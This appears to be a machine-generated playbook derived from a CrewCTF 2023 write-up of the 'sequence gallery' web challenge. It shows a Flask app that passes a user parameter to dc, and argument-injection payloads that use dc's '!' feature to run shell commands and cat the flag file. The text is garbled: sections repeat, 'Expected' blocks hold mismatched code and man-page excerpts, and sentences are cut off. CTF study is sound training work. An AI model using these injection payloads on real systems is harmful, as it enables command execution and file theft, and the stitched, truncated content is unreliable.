# sequence gallery

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6E3D1433321C3836`
> Repository: siunam321/CTF-Writeups
> Original path: CrewCTF-2023/Web/sequence_gallery/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/CrewCTF-2023/Web/sequence_gallery/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** CrewCTF 2023
**Difficulty:** 

## Description

101 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

101 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for sequence gallery and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python, file

## Phases

### enumeration: Enumeration

Home page: In here, we can click the "View" button to see the output of each functions: In this challenge, we can download a file: In dist/src/main.py, we can see the web application's logic: In route /, when the sequence GET parameter is given, it'll strip out all rest of the path and ONLY extract the filename. Then, it'll append .dc to the filename. For example, parameter value power will become power.dc. Moreover, if the sequence GET parameter's value contains a space character ( ) or flag, i

```bash
┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|14:51:57(HKT)]
└> unzip sequence_gallery.zip
Archive:  sequence_gallery.zip
   creating: dist/
   creating: dist/src/
  inflating: dist/src/factorial.dc
  inflating: dist/src/fibonacchi.dc
  inflating: dist/src/flag.txt
  inflating: dist/src/main.py
  inflating: dist/src/power.dc
   creating: dist/src/templates/
  inflating: dist/src/templates/index.html
```

**Expected:** import os
import sqlite3
import subprocess

from flask import Flask, request, render_template

app = Flask(__name__)

@app.get('/')
def index():
	sequence = request.args.get('sequence', None)
	if sequence is None:
		return render_template('index.html')

	script_file = os.path.basename(sequence + '.dc')
	if ' ' in script_file or 'flag' in script_file:
		return ':('

	proc = subprocess.run(
		['dc', script_file], 
		capture_output=True,
		text=True,
		timeout=1,
	)
	output = proc.stdout

	return render_template('index.html', output=output)

if __name__ == '__main__':
	app.run(host='0.0.0.0', port=8080)

### exploitation: Exploitation

Now, in subprocess.run() method it doesn't have Shell=True, however it doesn't mean it's not vulnerable. Our sequence GET parameter's value is being parsed as an argument in the dc command, thus it's very likely to be *vulnerable to argument injection*: Nice! We can now confirm it's vulnerable to argument injection. Hmm... I wonder what's dc in Linux... Let's install and view it's man page: With that said, it's basically a *calculator*. However, when I was reading the man page, I found this: Wow

```bash
-e !id
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:45(HKT)]
└> sudo apt install dc
[...]
┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:47(HKT)]
└> man dc
[...]
DESCRIPTION
       dc  is  a  reverse-polish  desk calculator which supports unlimited precision arithmetic.  It
       also allows you to define and call macros.  Normally dc reads from the standard input; if any
       command arguments are given to it, they are filenames, and dc reads and executes the contents
       of the files before reading from standard input.  All normal output is  to  standard  output;
       all error output is to standard error.

       A  reverse-polish  calculator  stores numbers on a stack.  Entering a number pushes it on the
       stack.  Arithmetic operations pop arguments off the stack and push the results.

       To enter a number in dc, type the digits (using upper case letters A through  F  as  "digits"
       when working with inp
...
[...]
Miscellaneous
       !      Will run the rest of the line as a system command.  Note that parsing of the  !  commands take precedence, so if you want to run a c

### exploitation: Exploitation (command 2)

Now, in subprocess.run() method it doesn't have Shell=True, however it doesn't mean it's not vulnerable. Our sequence GET parameter's value is being parsed as an argument in the dc command, thus it's very likely to be *vulnerable to argument injection*: Nice! We can now confirm it's vulnerable to argument injection. Hmm... I wonder what's dc in Linux... Let's install and view it's man page: With that said, it's basically a *calculator*. However, when I was reading the man page, I found this: Wow

```bash
-e"!id
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:45(HKT)]
└> sudo apt install dc
[...]
┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:47(HKT)]
└> man dc
[...]
DESCRIPTION
       dc  is  a  reverse-polish  desk calculator which supports unlimited precision arithmetic.  It
       also allows you to define and call macros.  Normally dc reads from the standard input; if any
       command arguments are given to it, they are filenames, and dc reads and executes the contents
       of the files before reading from standard input.  All normal output is  to  standard  output;
       all error output is to standard error.

       A  reverse-polish  calculator  stores numbers on a stack.  Entering a number pushes it on the
       stack.  Arithmetic operations pop arguments off the stack and push the results.

       To enter a number in dc, type the digits (using upper case letters A through  F  as  "digits"
       when working with inp
...
[...]
Miscellaneous
       !      Will run the rest of the line as a system command.  Note that parsing of the  !  commands take precedence, so if you want to run a c

### exploitation: Exploitation (command 3)

Now, in subprocess.run() method it doesn't have Shell=True, however it doesn't mean it's not vulnerable. Our sequence GET parameter's value is being parsed as an argument in the dc command, thus it's very likely to be *vulnerable to argument injection*: Nice! We can now confirm it's vulnerable to argument injection. Hmm... I wonder what's dc in Linux... Let's install and view it's man page: With that said, it's basically a *calculator*. However, when I was reading the man page, I found this: Wow

```bash
-e"!cat$IFS*.txt%0A
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:45(HKT)]
└> sudo apt install dc
[...]
┌[siunam♥Mercury]-(~/ctf/CrewCTF-2023/Web/sequence_gallery)-[2023.07.08|15:01:47(HKT)]
└> man dc
[...]
DESCRIPTION
       dc  is  a  reverse-polish  desk calculator which supports unlimited precision arithmetic.  It
       also allows you to define and call macros.  Normally dc reads from the standard input; if any
       command arguments are given to it, they are filenames, and dc reads and executes the contents
       of the files before reading from standard input.  All normal output is  to  standard  output;
       all error output is to standard error.

       A  reverse-polish  calculator  stores numbers on a stack.  Entering a number pushes it on the
       stack.  Arithmetic operations pop arguments off the stack and push the results.

       To enter a number in dc, type the digits (using upper case letters A through  F  as  "digits"
       when working with inp
...
[...]
Miscellaneous
       !      Will run the rest of the line as a system command.  Note that parsing of the  !  commands take precedence, so if you want to run a c

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `CrewCTF-2023/Web/sequence_gallery/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/CrewCTF-2023/Web/sequence_gallery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
